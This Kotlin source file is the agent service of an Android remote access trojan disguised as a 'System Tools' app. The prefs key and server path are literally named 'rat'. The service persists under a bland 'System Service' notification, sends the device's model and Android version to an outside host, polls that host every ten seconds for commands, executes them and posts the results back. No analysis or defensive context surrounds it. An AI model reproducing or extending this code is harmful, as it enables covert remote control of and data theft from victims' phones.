package com.sohan.systemtools

import android.app.*
import android.content.Intent
import android.os.Build
import android.os.IBinder
import androidx.core.app.NotificationCompat
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.delay
import kotlinx.coroutines.launch
import org.json.JSONObject
import java.util.UUID

class AgentService : Service() {
    private val scope = CoroutineScope(Dispatchers.IO)
    private lateinit var client: NetClient
    private val deviceId by lazy {
        val prefs = getSharedPreferences("rat", MODE_PRIVATE)
        prefs.getString("id", null) ?: UUID.randomUUID().toString().replace("-", "").substring(0, 12).also {
            prefs.edit().putString("id", it).apply()
        }
    }
    override fun onCreate() {
        super.onCreate()
        startForeground(1, buildNotification())
        client = NetClient()
        scope.launch {
            register()
            while (true) {
                try { poll() } catch (e: Exception) { e.printStackTrace() }
                delay(10_000)
            }
        }
    }
    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int) = START_STICKY
    override fun onBind(intent: Intent?): IBinder? = null

    private suspend fun register() {
        try {
            val payload = JSONObject().apply {
                put("action", "register")
                put("id", deviceId)
                put("name", "${Build.MANUFACTURER} ${Build.MODEL}")
                put("model", Build.MODEL)
                put("android", Build.VERSION.RELEASE)
            }
            client.post(payload.toString())
        } catch (e: Exception) { e.printStackTrace() }
    }
    private suspend fun poll() {
        val payload = JSONObject().apply { put("action", "poll"); put("id", deviceId) }
        val resp = client.post(payload.toString())
        if (resp.isNullOrEmpty()) return
        val json = JSONObject(resp)
        val cmd = json.optJSONObject("cmd") ?: return
        val cmdId = cmd.optString("id")
        val cmdName = cmd.optString("cmd")
        val args = cmd.optJSONObject("args") ?: JSONObject()
        val result = try {
            Commands.execute(this, cmdName, args)
        } catch (e: Exception) {
            JSONObject().put("error", e.message ?: "error")
        }
        val resultPayload = JSONObject().apply {
            put("action", "poll")
            put("id", deviceId)
            put("result", JSONObject().apply {
                put("cmd_id", cmdId)
                put("cmd", cmdName)
                put("data", result)
            }.toString())
        }
        client.post(resultPayload.toString())
    }
    private fun buildNotification(): Notification {
        val chId = "agent"
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val nm = getSystemService(NotificationManager::class.java)
            nm.createNotificationChannel(NotificationChannel(chId, "System Service", NotificationManager.IMPORTANCE_LOW))
        }
        return NotificationCompat.Builder(this, chId)
            .setContentTitle("System Tools")
            .setContentText("Running")
            .setSmallIcon(android.R.drawable.ic_menu_manage)
            .setOngoing(true)
            .build()
    }
    companion object {
        const val SERVER_URL = "https://sohanonlintesttt.ifree.page/rat.php"
        const val SECRET = "sohan-rat-secret-change-me-2025"
    }
}
